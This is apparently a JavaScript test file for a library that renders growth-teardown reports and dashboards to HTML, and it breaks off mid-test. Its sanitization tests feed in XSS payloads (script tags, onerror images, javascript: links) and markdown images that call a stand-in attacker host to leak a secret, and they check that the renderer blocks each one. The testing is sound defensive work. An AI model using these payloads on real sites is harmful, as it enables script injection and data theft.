import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { dirname, resolve } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import { createElement } from "react";
import { renderToString } from "react-dom/server";

import * as browserEntry from "../dist/index.js";
import {
  blockDrawable,
  citedEvidence,
  citeLeadLength,
  compositeScore,
  coverRestArea,
  DEFAULT_MESSAGES,
  drawnFigure,
  excerptClip,
  figureHomes,
  figurePointers,
  fitRows,
  isFigureOnly,
  layoutBody,
  marginPiles,
  normalizeTeardownInput,
  PlaybookCardView,
  RendererProvider,
  safeHttpUrl,
} from "../dist/index.js";
import {
  getLocaleMessages,
  SUPPORTED_LOCALES,
} from "../dist/locales/index.js";
import {
  exportTeardownHtml,
  getRendererCss,
  getWorkspaceCss,
  RENDERER_CSS,
  renderDashboardHtml,
  renderSiteResearchHtml,
  renderTeardownToHtml,
  STANDALONE_SCRIPT_CSP_HASH,
} from "../dist/ssr.js";

function buildCompleteTeardown() {
  return {
    id: "td-acme-001",
    site: "acme-tools.example",
    title: "Acme Tools Growth Teardown",
    tagline: "How a single-purpose browser converter scaled through programmatic landing pages.",
    language: "en",
    created_at: "2026-11-20",
    plan_id: "plan-42",
    one_pager: {
      headline: "Programmatic utility pages drive 82% of visits with lean solo infrastructure [e1].",
      why_it_grew: "Long-tail format conversion pages capture high-intent search queries [e1, e2].",
      channels: "Organic search dominates; direct bookmarks supply repeat usage [e1].",
      revenue: "Freemium subscriptions plus lightweight web display placements [e2].",
      time_to_build: "4 to 6 weeks for a focused MVP with core converters.",
      main_risk: "Search algorithm shifts affecting thin programmatic pages [e3].",
    },
    key_facts: {
      revenue: {
        low: 18000,
        high: 25000,
        unit: "usd",
        per: "month",
        status: "estimated",
        as_of: "2026-11-01",
        refs: ["e2"],
      },
      visits: {
        value: 1450000,
        change: 0.24,
        spark: [820000, 910000, 1050000, 1210000, 1340000, 1450000],
        as_of: "2026-11-01",
        refs: ["e1"],
      },
      time_to_traction: {
        value: 8,
        unit: "months",
        note: "First 100k monthly visits",
        refs: ["e1"],
      },
      engine: {
        primary: "programmatic_seo",
        note: "420 converter routes",
        refs: ["e1"],
      },
      dependency: {
        value: 82,
        channel: "Organic Search",
        refs: ["e1"],
      },
      build_time: {
        low: 4,
        high: 6,
        unit: "weeks",
      },
    },
    scorecard: {
      scores: {
        replication: { score: 8.5, note: "Clear technical scope and public templates." },
        traffic: { score: 8.0, note: "Consistent non-branded demand." },
        monetization: { score: 6.5, note: "Modest conversion from free utility users." },
        defensibility: { score: 5.5, note: "Low switching costs." },
        market: { score: 7.5, note: "Broad cross-industry file conversion volume." },
      },
      summary: "Strong replication candidate with transparent search acquisition [e1].",
      refs: ["e1"],
    },
    chapters: [
      {
        key: "growth",
        title: "Growth Engine & Traffic",
        subtitle: "Search demand, channel concentration, and paid signals.",
        sections: [
          {
            heading: "Traffic and Search Footprint",
            body:
              "Acme Tools attracts 1.45M monthly visits led by non-branded converter terms [e1]. See [fig:traffic-fig] and [fig:seo-fig].\n\n" +
              "[fig:traffic-fig]\n\n" +
              "[fig:seo-fig]\n\n" +
              "```ts\nconst route = '/convert/pdf-to-png';\n```",
            takeaway: "Non-branded utility pages supply durable top-of-funnel acquisition [e1].",
          },
          {
            heading: "Clusters, Paid Signals, and Product Surface",
            body:
              "Cluster coverage spans five primary format families [e2].\n\n" +
              "[fig:cluster-fig]\n\n" +
              "[fig:ads-fig]\n\n" +
              "[fig:product-fig]",
          },
        ],
      },
      {
        key: "monetization",
        title: "Unit Economics & Evidence Checks",
        sections: [
          {
            heading: "Core Figures",
            body:
              "All figure primitives render consistently across server and client environments [e2, e3].\n\n" +
              "[fig:fig-kpis]\n\n" +
              "[fig:fig-bars-h]\n\n" +
              "[fig:fig-bars-v]\n\n" +
              "[fig:fig-line]\n\n" +
              "[fig:fig-share-stack]\n\n" +
              "[fig:fig-share-donut]\n\n" +
              "[fig:fig-change]\n\n" +
              "[fig:fig-calc]\n\n" +
              "[fig:fig-bullbear-cols]\n\n" +
              "[fig:fig-bullbear-pairs]\n\n" +
              "[fig:fig-table-plain]\n\n" +
              "[fig:fig-table-verdict]\n\n" +
              "[fig:fig-table-steps]\n\n" +
              "[fig:fig-table-grouped]\n\n" +
              "[fig:fig-table-timeline]\n\n" +
              "[fig:fig-probe]\n\n" +
              "[fig:fig-contrast]\n\n" +
              "[fig:fig-quotes]\n\n" +
              "[fig:fig-plan]\n\n" +
              "[fig:fig-shot]\n\n" +
              "[fig:fig-media]",
          },
        ],
      },
    ],
    figures: [
      { id: "traffic-fig", chapter: "growth", kind: "data_block", block: "traffic-block", title: "Traffic Overview", takeaway: "Steady climb over 6 months [e1]." },
      { id: "seo-fig", chapter: "growth", kind: "data_block", block: "seo-panel", title: "Search Footprint", takeaway: "High non-branded ratio [e1]." },
      { id: "cluster-fig", chapter: "growth", kind: "data_block", block: "cluster-panel", title: "Keyword Clusters" },
      { id: "ads-fig", chapter: "growth", kind: "data_block", block: "ads-panel", title: "Paid Ads Check" },
      { id: "product-fig", chapter: "growth", kind: "data_block", block: "product-panel", title: "Product & Store Listings" },
      {
        id: "fig-kpis",
        chapter: "monetization",
        kind: "kpis",
        title: "Key Economics",
        items: [
          { label: "Pro Plan", value: 9, unit: "usd", per: "month", status: "verified", refs: ["e2"] },
          { label: "Estimated Conversion", value: 1.4, unit: "pct", status: "estimated" },
        ],
      },
      {
        id: "fig-bars-h",
        chapter: "monetization",
        kind: "bars",
        orientation: "horizontal",
        unit: "visits",
        title: "Top Tool Categories",
        items: [
          { label: "PDF Converters", value: 640000, highlight: true, refs: ["e1"] },
          { label: "Image Resize & WebP", value: 420000 },
          { label: "Audio Extractors", value: 210000 },
        ],
      },
      {
        id: "fig-bars-v",
        chapter: "monetization",
        kind: "bars",
        orientation: "vertical",
        unit: "usd",
        title: "Quarterly Revenue Estimate",
        items: [
          { label: "Q1", value: 42000 },
          { label: "Q2", value: 51000 },
          { label: "Q3", value: 63000, highlight: true },
          { label: "Q4", value: 71000 },
        ],
      },
      {
        id: "fig-line",
        chapter: "monetization",
        kind: "line",
        unit: "visits",
        title: "Multi-series Growth",
        series: [
          {
            name: "Organic",
            points: [
              { x: "2026-06", y: 700000 },
              { x: "2026-08", y: 950000 },
              { x: "2026-10", y: 1180000 },
            ],
          },
          {
            name: "Direct",
            points: [
              { x: "2026-06", y: 120000 },
              { x: "2026-08", y: 180000 },
              { x: "2026-10", y: 270000 },
            ],
          },
        ],
      },
      {
        id: "fig-share-stack",
        chapter: "monetization",
        kind: "share",
        unit: "pct",
        title: "Revenue Mix",
        slices: [
          { label: "Subscriptions", value: 68 },
          { label: "API Credits", value: 22 },
          { label: "Ads", value: 10 },
        ],
      },
      {
        id: "fig-share-donut",
        chapter: "monetization",
        kind: "share",
        unit: "pct",
        title: "Device & Format Mix",
        slices: [
          { label: "PDF", value: 30 },
          { label: "PNG", value: 20 },
          { label: "WebP", value: 15 },
          { label: "SVG", value: 12 },
          { label: "MP4", value: 13 },
          { label: "Other", value: 10 },
        ],
      },
      {
        id: "fig-change",
        chapter: "monetization",
        kind: "change",
        unit: "visits",
        beforeLabel: "2025",
        afterLabel: "2026",
        title: "Year-over-Year Shift",
        items: [
          { label: "Organic Visits", before: 520000, after: 1180000 },
          { label: "Direct Visits", before: 140000, after: 270000 },
        ],
      },
      {
        id: "fig-calc",
        chapter: "monetization",
        kind: "calc",
        title: "Monthly Revenue Back-of-Envelope",
        formula: "Visits * Conversion * ARPU",
        ops: ["*", "*"],
        inputs: [
          { label: "Monthly Visits", value: 1450000, unit: "visits", refs: ["e1"] },
          { label: "Paid Conversion", value: 0.16, unit: "pct" },
          { label: "Monthly Price", value: 9, unit: "usd" },
        ],
        result: { label: "Estimated MRR", value: 20880, unit: "usd", per: "month" },
      },
      {
        id: "fig-bullbear-cols",
        chapter: "monetization",
        kind: "bull_bear",
        title: "Strategic Thesis",
        bull: [{ title: "Compounding SEO", text: "Every new format pair adds indexable surface [e1]." }],
        bear: [{ title: "Commoditization", text: "OS-native tools erode basic file converters [e3]." }],
      },
      {
        id: "fig-bullbear-pairs",
        chapter: "monetization",
        kind: "bull_bear",
        title: "Point-by-Point Debate",
        pairs: [
          { topic: "Retention", bull: "Bookmarks bring back 25% of users.", bear: "One-off searches churn immediately." },
        ],
      },
      {
        id: "fig-table-plain",
        chapter: "monetization",
        kind: "table",
        title: "Pricing Tiers",
        columns: ["Tier", "Price", "Limit"],
        rows: [
          { label: "Free", cells: [{ text: "$0" }, { text: "10 MB / file" }] },
          { label: "Pro", cells: [{ text: "$9/mo" }, { text: "2 GB / file" }] },
        ],
      },
      {
        id: "fig-table-verdict",
        chapter: "monetization",
        kind: "table",
        title: "Technical Readiness",
        columns: ["Check", "Observation"],
        rows: [
          { label: "Client-side WASM", cells: [{ text: "Zero upload cost" }], verdict: "pass" },
          { label: "Mobile UX", cells: [{ text: "Dense upload modal" }], verdict: "warn" },
        ],
      },
      {
        id: "fig-table-steps",
        chapter: "monetization",
        kind: "table",
        title: "Onboarding Flow",
        columns: ["Step", "Action"],
        rows: [
          { label: "Drop file", step: "1", cells: [{ text: "No login required" }] },
          { label: "Download", step: "2", cells: [{ text: "Pro upsell for batch mode" }] },
        ],
      },
      {
        id: "fig-table-grouped",
        chapter: "monetization",
        kind: "table",
        title: "Infrastructure Breakdown",
        columns: ["Component", "Choice"],
        rows: [
          { label: "Edge CDN", group: "Delivery", cells: [{ text: "Static HTML + WASM" }] },
          { label: "Billing", group: "Payments", cells: [{ text: "Hosted checkout" }] },
        ],
      },
      {
        id: "fig-table-timeline",
        chapter: "monetization",
        kind: "table",
        title: "Launch Milestones",
        columns: ["Date", "Milestone"],
        rows: [
          { label: "2024-03", cells: [{ text: "Initial 12 converters launched" }] },
          { label: "2025-05", cells: [{ text: "Crossed 500k monthly visits" }] },
        ],
      },
      {
        id: "fig-probe",
        chapter: "monetization",
        kind: "probe_log",
        title: "Live Product Probes",
        checks: [
          { label: "Homepage", target: "https://acme-tools.example/", result: "ok", status: 200, latencyMs: 145 },
          { label: "Batch API", target: "https://acme-tools.example/api/batch", result: "block", status: 403, note: "Requires Pro token" },
        ],
      },
      {
        id: "fig-contrast",
        chapter: "monetization",
        kind: "contrast",
        title: "Claim vs Verification",
        pairs: [
          { topic: "Offline processing", left: "Marketing claims zero uploads.", right: "Network trace confirms WASM execution.", relation: "supports", refs: ["e2"] },
        ],
      },
      {
        id: "fig-quotes",
        chapter: "monetization",
        kind: "quotes",
        title: "User Feedback",
        quotes: [
          {
            author: "Jordan Lee",
            role: "Designer",
            text: "Fastest PDF to SVG converter without an account wall.",
            source: "Community forum",
            date: "2026-10-12",
            url: "https://forum.example/thread/123",
            rating: 4.8,
            likes: 42,
            refs: ["e3"],
          },
        ],
      },
      {
        id: "fig-plan",
        chapter: "monetization",
        kind: "build_plan",
        title: "6-Week Replication Plan",
        unit: "weeks",
        total: { low: 4, high: 6, unit: "weeks" },
        phases: [
          { label: "Core converter engine", start: 0, duration: 2, owner: "Engineer", deliverable: "WASM pipeline" },
          { label: "Programmatic pages", start: 2, duration: 2, owner: "Growth", deliverable: "200 route templates" },
          { label: "Billing & batch mode", start: 4, duration: 2, owner: "Engineer", deliverable: "Pro checkout" },
        ],
      },
      {
        id: "fig-shot",
        chapter: "monetization",
        kind: "screenshot",
        title: "Landing Page Capture",
        path: "shots/home.png",
        alt: "Acme Tools homepage screenshot",
        url: "https://acme-tools.example/",
        capturedAt: "2026-11-18",
      },
      {
        id: "fig-media",
        chapter: "monetization",
        kind: "media",
        title: "Workflow Captures",
        items: [
          { path: "shots/upload.png", alt: "Upload screen", label: "Upload step", aspect: "wide" },
          { path: "shots/result.png", alt: "Download screen", label: "Download step", aspect: "tall" },
        ],
      },
    ],
    data_blocks: {
      "traffic-block": {
        domain: "acme-tools.example",
        asOf: "2026-11-01",
        monthlyVisits: 1450000,
        monthly: [
          { date: "2026-06", visits: 820000 },
          { date: "2026-07", visits: 910000 },
          { date: "2026-08", visits: 1050000 },
          { date: "2026-09", visits: 1210000 },
          { date: "2026-10", visits: 1340000 },
          { date: "2026-11", visits: 1450000 },
        ],
        channels: { search: 82, direct: 12, referrals: 4, social: 2 },
        countries: [
          { country: "United States", code: "US", share: 38 },
          { country: "Germany", code: "DE", share: 11 },
          { country: "United Kingdom", code: "GB", share: 9 },
        ],
        engagement: { bounceRate: 54, pagesPerVisit: 2.3, avgVisitDuration: 132 },
        rank: { global: 34210 },
      },
      "seo-panel": {
        asOf: "2026-11-01",
        organicTraffic: 1180000,
        organicKeywords: 18400,
        brandShare: 14,
        nonBrandShare: 86,
        domainRating: 58,
        referringDomains: 1920,
        terms: [
          { term: "pdf to png online", share: 18, position: 2 },
          { term: "acme tools", share: 14, branded: true, position: 1 },
          { term: "webp to jpg converter", share: 11, position: 3 },
        ],
        markets: [
          { country: "US", code: "US", share: 41 },
          { country: "DE", code: "DE", share: 12 },
        ],
      },
      "cluster-panel": {
        asOf: "2026-11-01",
        clusters: [
          {
            name: "PDF Conversion",
            share: 44,
            traffic: 640000,
            keywords: 6200,
            pages: 140,
            intent: "Transactional",
            sampleTerms: ["pdf to png", "pdf to svg"],
            example: "/convert/pdf-to-png",
            exampleUrl: "https://acme-tools.example/convert/pdf-to-png",
          },
        ],
      },
      "ads-panel": {
        asOf: "2026-11-01",
        networks: [
          { network: "google", active: true, activeCount: 4, since: "2026-04-01", formats: ["Search"] },
          { network: "meta", active: false },
          { network: "tiktok", active: null },
        ],
      },
      "product-panel": {
        asOf: "2026-11-01",
        name: "Acme Tools",
        category: "Productivity",
        pricingModel: "Freemium",
        platforms: ["Web", "Chrome Extension"],
        highlights: ["Browser-local processing", "No signup for single files"],
        media: [
          { kind: "image", path: "shots/ext.png", alt: "Extension popup", label: "Chrome popup" },
          { kind: "youtube", path: "yt", alt: "Demo video", label: "2-min walkthrough", url: "https://www.youtube.com/watch?v=dQw4w9WgXcQ" },
        ],
        stores: [
          {
            store: "chrome",
            name: "Acme Quick Convert",
            status: "active",
            url: "https://chromewebstore.google.com/detail/acme/abc",
            developer: "Acme Studio",
            rating: 4.7,
            ratingCount: 1240,
            installs: 80000,
            price: 0,
            inAppPurchases: [{ label: "Pro", price: 9 }],
            genre: "Productivity",
            version: "2.4.1",
            sizeBytes: 2_400_000,
            languages: ["English", "German"],
            privacy: [{ category: "Diagnostics", purposes: ["Crash logs"] }],
          },
        ],
      },
    },
    evidence: [
      {
        id: "e1",
        title: "Monthly traffic estimate snapshot",
        url: "https://acme-tools.example/stats",
        source: "Traffic overview",
        date: "2026-11-01",
        claim_type: "estimated",
        quote: "1.45M monthly visits with 82% organic search.",
      },
      {
        id: "e2",
        title: "Acme Tools Pricing Page",
        url: "https://acme-tools.example/pricing",
        source: "Official site",
        date: "2026-11-15",
        claim_type: "verified",
        quote: "Pro tier priced at $9/month with 2 GB file limit.",
      },
      {
        id: "e3",
        title: "Community Discussion Thread",
        url: "https://forum.example/thread/123",
        source: "Forum",
        date: "2026-10-12",
        claim_type: "self_reported",
      },
    ],
    coverage: {
      answered: 18,
      total: 20,
      gaps: [{ question: "churn_rate", title: "Monthly churn rate", reason: "Not publicly disclosed." }],
    },
  };
}

test("pure refs and model helpers work accurately", () => {
  assert.deepEqual(citedEvidence("Grew fast [e1, e2] and held [e1]."), ["e1", "e2"]);
  assert.deepEqual(figurePointers("See [fig:traffic-fig] and [fig:seo-fig]."), ["traffic-fig", "seo-fig"]);
  assert.equal(isFigureOnly("  [fig:traffic-fig]  "), true);
  assert.equal(isFigureOnly("Text [fig:traffic-fig]"), false);
  const adversarial = `${"[fig:traffic-fig] ".repeat(35)}!`;
  const t0 = Date.now();
  assert.equal(isFigureOnly(adversarial), false);
  assert.ok(Date.now() - t0 < 100, "isFigureOnly must not backtrack exponentially");
  assert.equal(compositeScore({ replication: 8, traffic: 7, monetization: 6 }), 7);
  assert.equal(compositeScore({ replication: 8, traffic: 7 }), null);
  assert.equal(safeHttpUrl("https://example.com/ok"), "https://example.com/ok");
  assert.equal(safeHttpUrl("javascript:alert(1)"), null);
  assert.equal(safeHttpUrl("data:text/html,<script>alert(1)</script>"), null);
  assert.equal(safeHttpUrl("vbscript:msgbox(1)"), null);

  const td = normalizeTeardownInput(buildCompleteTeardown());
  assert.equal(blockDrawable("traffic-block", td.data_blocks["traffic-block"]), true);
  assert.equal(blockDrawable("seo-panel", td.data_blocks["seo-panel"]), true);
  assert.equal(blockDrawable("cluster-panel", td.data_blocks["cluster-panel"]), true);
  assert.equal(blockDrawable("ads-panel", td.data_blocks["ads-panel"]), true);
  assert.equal(blockDrawable("product-panel", td.data_blocks["product-panel"]), true);

  const homes = figureHomes(td);
  assert.equal(homes.placedInBody.has("traffic-fig"), true);
  assert.equal(homes.placedInBody.has("fig-kpis"), true);

  const blocks = layoutBody("Intro [e1]\n\n[fig:traffic-fig]\n\nOutro");
  assert.equal(blocks.length, 3);
  assert.equal(blocks[1].kind, "figures");
  assert.deepEqual(blocks[1].figureIds, ["traffic-fig"]);

  // Verify draft row/cell materialization into native calc figure
  const calcFig = drawnFigure({
    id: "draft-calc",
    chapter: "monetization",
    kind: "calc",
    title: "Draft Calc",
    ops: ["*"],
    rows: [
      { label: "Users", cells: [{ value: 1000 }] },
      { label: "ARPU", cells: [{ value: 10 }] },
    ],
    result: { label: "MRR", unit: "usd" },
  });
  assert.equal(calcFig?.kind, "calc");
  assert.equal(calcFig?.result.value, 10000);
});

test("renderTeardownToHtml renders all figure kinds, data blocks, citations, scorecard, and one-pager", () => {
  const td = buildCompleteTeardown();
  const html = renderTeardownToHtml(td, {
    mediaUrl: (p) => `https://cdn.example/${p}`,
  });

  // One-pager, key facts, scorecard, chapters, citations, evidence
  assert.match(html, /mt-pager/);
  assert.match(html, /Programmatic utility pages drive 82%/);
  assert.match(html, /Programmatic SEO/);
  assert.match(html, /rq-radar-svg/);
  assert.match(html, /href="#src-e1"/);
  assert.match(html, /id="src-e1"/);
  assert.match(html, /id="fig-traffic-fig"/);
  assert.match(html, /id="fig-seo-fig"/);
  assert.match(html, /id="fig-cluster-fig"/);
  assert.match(html, /id="fig-ads-fig"/);
  assert.match(html, /id="fig-product-fig"/);

  // Data blocks content
  assert.match(html, /rq-panel--traffic/);
  assert.match(html, /rq-panel--seo/);
  assert.match(html, /rq-panel--clusters/);
  assert.match(html, /rq-panel--ads/);
  assert.match(html, /rq-panel--product/);
  assert.match(html, /Acme Quick Convert/);
  assert.match(html, /rq-stars/);

  // All figure kinds
  assert.match(html, /rq-kpis/);
  assert.match(html, /rq-hbars/);
  assert.match(html, /rq-vbars/);
  assert.match(html, /rq-line-wrap/);
  assert.match(html, /rq-share-stack/);
  assert.match(html, /rq-share-donut/);
  assert.match(html, /rq-change/);
  assert.match(html, /rq-calc/);
  assert.match(html, /rq-bullbear--cols/);
  assert.match(html, /rq-bullbear--pairs/);
  assert.match(html, /rq-table--plain/);
  assert.match(html, /rq-table--verdict/);
  assert.match(html, /rq-table--steps/);
  assert.match(html, /rq-table--grouped/);
  assert.match(html, /rq-timeline--figure/);
  assert.match(html, /rq-table--probe/);
  assert.match(html, /rq-contrast/);
  assert.match(html, /rq-quotes/);
  assert.match(html, /rq-plan/);
  assert.match(html, /rq-shot/);
  assert.match(html, /rq-strip/);

  // Coverage gaps & code block
  assert.match(html, /Monthly churn rate/);
  assert.match(html, /mt-code-wrap/);
});

test("XSS sanitization blocks script injection and unsafe URLs across Markdown and SSR wrappers", () => {
  const malicious = {
    id: "xss-1",
    site: 'evil.example"><script>alert(1)</script>',
    title: "<script>alert('title')</script>Report",
    chapters: [
      {
        key: "overview",
        title: "Security Check",
        sections: [
          {
            heading: "Untrusted Input",
            body:
              'Hello <script>alert("body")</script> and <img src=x onerror=alert(2)>.\n\n' +
              "[Bad JS](javascript:alert(3)) [Bad Data](data:text/html,<script>alert(4)</script>) " +
              "[Bad VBS](vbscript:msgbox(1)) [Good](https://safe.example/page)",
          },
        ],
      },
    ],
    evidence: [
      {
        id: "e1",
        title: "<script>alert('ev')</script>Ref",
        url: "javascript:alert(5)",
      },
    ],
  };

  const frag = renderTeardownToHtml(malicious);
  assert.equal(frag.includes("<script"), false);
  assert.equal(frag.includes("<img"), false);
  assert.equal(/<[^>]*\bonerror\s*=/i.test(frag), false);
  assert.equal(frag.includes('href="javascript:'), false);
  assert.equal(frag.includes('href="data:'), false);
  assert.equal(frag.includes('href="vbscript:'), false);
  assert.match(frag, /&lt;script&gt;alert/);
  assert.match(frag, /href="https:\/\/safe\.example\/page"/);

  const exported = exportTeardownHtml(malicious, {
    backHref: "javascript:alert(6)",
    inlineCss: "body { color: red; } </style><script>alert(7)</script>",
  });
  assert.equal(exported.includes("</style><script>alert(7)"), false);
  const withoutStyle = exported.replace(/<style>[\s\S]*?<\/style>/g, "");
  assert.equal(withoutStyle.includes("<script>alert("), false);
  assert.equal(exported.includes('href="javascript:'), false);
  assert.match(exported, /<title>&lt;script&gt;alert\(&#39;title&#39;\)&lt;\/script&gt;Report<\/title>/);
});

test("exportTeardownHtml emits a complete zero-network standalone HTML document with inline CSS", () => {
  const css = getRendererCss();
  assert.ok(css.length > 5000, "bundled CSS should be loaded");
  assert.equal(RENDERER_CSS, css);

  const html = exportTeardownHtml(buildCompleteTeardown(), {
    backHref: "/",
    siteResearchHref: "/sites/acme-tools.example",
  });

  assert.ok(html.startsWith("<!doctype html>"));
  assert.match(html, /<style>[\s\S]*\.rq-panel[\s\S]*\.mt-doc[\s\S]*@media print[\s\S]*<\/style>/);
  assert.match(html, /data-qw-theme-toggle="true"/);
  assert.match(html, /data-qw-print-btn="true"/);
  assert.match(html, /href="\/sites\/acme-tools\.example"/);

  // Zero external network requests
  assert.equal(/<script[^>]+src=/i.test(html), false);
  assert.equal(/<link[^>]+href=["']https?:/i.test(html), false);
  assert.equal(html.includes("/favicons/"), false);
});

test("renderDashboardHtml renders sites, teardowns, live search, and connection badge", () => {
  const html = renderDashboardHtml({
    connection: {
      connected: true,
      account: "builder@example.com",
      credits: 420,
    },
    sites: [
      {
        site: "acme-tools.example",
        findingCount: 24,
        staleCount: 2,
        teardownCount: 1,
        updatedAt: "2026-11-20",
      },
      {
        site: "notes-app.example",
        findingCount: 11,
        teardownCount: 0,
      },
    ],
    teardowns: [
      {
        id: "td-acme-001",
        site: "acme-tools.example",
        title: "Acme Tools Growth Teardown",
        headline: "Programmatic utility pages drive 82% of visits.",
        created_at: "2026-11-20",
        chapter_count: 5,
        figure_count: 14,
      },
    ],
  });

  assert.ok(html.startsWith("<!doctype html>"));
  assert.match(html, /data-qw-search="true"/);
  assert.match(html, /data-qw-filter-item="site"/);
  assert.match(html, /data-qw-filter-item="teardown"/);
  assert.match(html, /qw-viewer-conn--on/);
  assert.match(html, /builder@example\.com/);
  assert.match(html, /420 credits/);
  assert.match(html, /24 findings/);
  assert.match(html, /Acme Tools Growth Teardown/);
  assert.equal(/<script[^>]+src=/i.test(html), false);
});

test("renderSiteResearchHtml renders findings grouped by unit, freshness, layers, and evidence appendix", () => {
  const html = renderSiteResearchHtml({
    site: "acme-tools.example",
    connection: { connected: false },
    findings: [
      {
        unit: "traffic",
        unitTitle: "Traffic & Acquisition",
        question: "traffic.monthly_visits",
        questionTitle: "Monthly website visits",
        layer: "official",
        status: "answered",
        freshness: "fresh",
        freshUntil: "2026-12-20",
        asOf: "2026-11-20",
        displayValue: "1.45M / month",
        statement: "Organic search contributes 82% of total traffic.",
        claimType: "estimated",
        evidenceIds: ["e1"],
      },
      {
        unit: "monetization",
        unitTitle: "Monetization",
        question: "pricing.tiers",
        questionTitle: "Subscription tiers",
        layer: "local",
        status: "answered",
        freshness: "stale",
        asOf: "2026-06-01",
        value: "$9/month Pro",
        statement: "Verified directly on [pricing](https://acme-tools.example/pricing).",
        claimType: "verified",
        evidenceIds: ["e2"],
      },
    ],
    evidence: [
      {
        id: "e1",
        title: "Traffic Snapshot",
        url: "https://acme-tools.example/stats",
        layer: "official",
        date: "2026-11-20",
        excerpt: "1.45M monthly visits",
      },
      {
        id: "e2",
        title: "Pricing Page",
        url: "https://acme-tools.example/pricing",
        layer: "local",
        date: "2026-06-01",
      },
    ],
    plans: [
      { id: "plan-42", preset: "standard", status: "completed", answeredCount: 18, questionCount: 20, createdAt: "2026-11-20" },
    ],
    teardowns: [
      { id: "td-acme-001", site: "acme-tools.example", title: "Acme Tools Teardown", created_at: "2026-11-20" },
    ],
  });

  assert.ok(html.startsWith("<!doctype html>"));
  assert.match(html, /Traffic &amp; Acquisition/);
  assert.match(html, /qw-badge--official/);
  assert.match(html, /qw-badge--local/);
  assert.match(html, /qw-badge--fresh/);
  assert.match(html, /qw-badge--stale/);
  assert.match(html, /1\.45M \/ month/);
  assert.match(html, /href="#src-e1"/);
  assert.match(html, /id="src-e1"/);
  assert.match(html, /id="src-e2"/);
  assert.match(html, /plan-42/);
  assert.match(html, /Acme Tools Teardown/);
  assert.equal(/<script[^>]+src=/i.test(html), false);
});

test("Markdown images in prose are blocked to prevent remote fetches and data exfiltration", () => {
  const td = {
    id: "img-block-1",
    site: "acme-tools.example",
    title: "Image Blocking Check",
    chapters: [
      {
        key: "overview",
        title: "Prose",
        sections: [
          {
            heading: "Injected Images",
            body:
              "Before ![leak](https://attacker.example/pixel?d=secret) middle " +
              "![](https://attacker.example/blank.gif) and linked " +
              "[![badge](https://attacker.example/badge.svg)](https://safe.example/ok) after.",
          },
        ],
      },
    ],
  };

  const frag = renderTeardownToHtml(td);
  assert.equal(frag.includes("<img"), false);
  assert.equal(frag.includes("attacker.example"), false);
  assert.match(frag, /Before/);
  assert.match(frag, /after\./);
  assert.match(frag, /href="https:\/\/safe\.example\/ok"/);

  const researchHtml = renderSiteResearchHtml({
    site: "acme-tools.example",
    findings: [
      {
        unit: "traffic",
        question: "traffic.note",
        layer: "local",
        status: "answered",
        freshness: "fresh",
        statement: "Finding with ![leak](https://attacker.example/pixel?d=secret) inside.",
      },
    ],
    evidence: [],
  });
  assert.equal(researchHtml.includes("<img"), false);
  assert.equal(researchHtml.includes("attacker.example"), false);
});

test("ScreenshotFigure, MediaFigure, and ProductPanel media never fall back to raw remote paths without mediaUrl", () => {
  const td = {
    id: "media-block-1",
    site: "acme-tools.example",
    title: "Media Resolution Check",
    chapters: [
      {
        key: "overview",
        title: "Screenshots",
        sections: [
          {
            heading: "Captures",
            body: "[fig:fig-remote-shot]\n\n[fig:fig-remote-media]\n\n[fig:fig-remote-product]",
          },
        ],
      },
    ],
    figures: [
      {
        id: "fig-remote-shot",
        chapter: "overview",
        kind: "screenshot",
        title: "Untrusted Screenshot",
        path: "https://attacker.example/x.png",
        alt: "Remote screenshot",
      },
      {
        id: "fig-remote-media",
        chapter: "overview",
        kind: "media",
        title: "Untrusted Media Strip",
        items: [
          { path: "https://attacker.example/a.png", alt: "Remote A" },
          { path: "http://attacker.example/b.png", alt: "Remote B" },
        ],
      },
      {
        id: "fig-remote-product",
        chapter: "overview",
        kind: "data_block",
        block: "product-panel",
        title: "Product Surface",
      },
    ],
    data_blocks: {
      "product-panel": {
        name: "Acme Tools",
        media: [{ kind: "image", path: "https://attacker.example/p.png", alt: "Product shot" }],
      },
    },
  };

  // Without mediaUrl
  const noResolver = renderTeardownToHtml(td);
  assert.equal(noResolver.includes("<img"), false);
  assert.equal(noResolver.includes("attacker.example"), false);
  assert.match(noResolver, /rq-media-removed/);

  // With mediaUrl returning null
  const nullResolver = renderTeardownToHtml(td, { mediaUrl: () => null });
  assert.equal(nullResolver.includes("<img"), false);
  assert.equal(nullResolver.includes("attacker.example"), false);
  assert.match(nullResolver, /rq-media-removed/);

  // Protocol-relative URL from mediaUrl is also rejected
  const protoRelative = renderTeardownToHtml(td, {
    mediaUrl: () => "//attacker.example/proto-rel.png",
  });
  assert.equal(protoRelative.includes("<img"), false);
  assert.equal(protoRelative.includes("attacker.example"), false);

  // Explicit safe data URI or same-origin path from mediaUrl is permitted
  const dataUri = "data:image/png;base64,iVBORw0KGgo=";
  const resolved = renderTeardownToHtml(td, {
    mediaUrl: (p) => (p.endsWith("x.png") ? dataUri : "/media/local.png"),
  });
  assert.match(resolved, /src="data:image\/png;base64,iVBORw0KGgo="/);
  assert.match(resolved, /src="\/media\/local\.png"/);
});

test("SSR HTML wrappers emit strict hash-based Content-Security-Policy meta tag with configurable img-src", () => {
  assert.match(STANDALONE_SCRIPT_CSP_HASH, /^'sha256-[A-Za-z0-9+/=]+'$/);
  const defaultCsp =
    `default-src 'none'; style-src 'unsafe-inline'; script-src ${STANDALONE_SCRIPT_CSP_HASH}; img-src data:; base-uri 'none'; form-action 'none'`;
  const selfCsp =
    `default-src 'none'; style-src 'unsafe-inline'; script-src ${STANDALONE_SCRIPT_CSP_HASH}; img-src 'self' data:; base-uri 'none'; form-action 'none'`;

  const expectedDefaultMeta = `<meta http-equiv="Content-Security-Policy" content="${defaultCsp}" />`;
  const expectedSelfMeta = `<meta http-equiv="Content-Security-Policy" content="${selfCsp}" />`;

  const td = buildCompleteTeardown();
  const dash = { sites: [], teardowns: [] };
  const research = { site: "acme-tools.example", findings: [], evidence: [] };

  const exported = exportTeardownHtml(td);
  assert.equal(exported.includes(expectedDefaultMeta), true);
  assert.equal(exported.includes("script-src 'unsafe-inline'"), false);
  const scriptMatch = exported.match(/<script>([\s\S]*?)<\/script>/);
  assert.ok(scriptMatch?.[1]);
  const actualHash = `'sha256-${createHash("sha256").update(scriptMatch[1], "utf8").digest("base64")}'`;
  assert.equal(actualHash, STANDALONE_SCRIPT_CSP_HASH);

  assert.equal(renderDashboardHtml(dash).includes(expectedDefaultMeta), true);
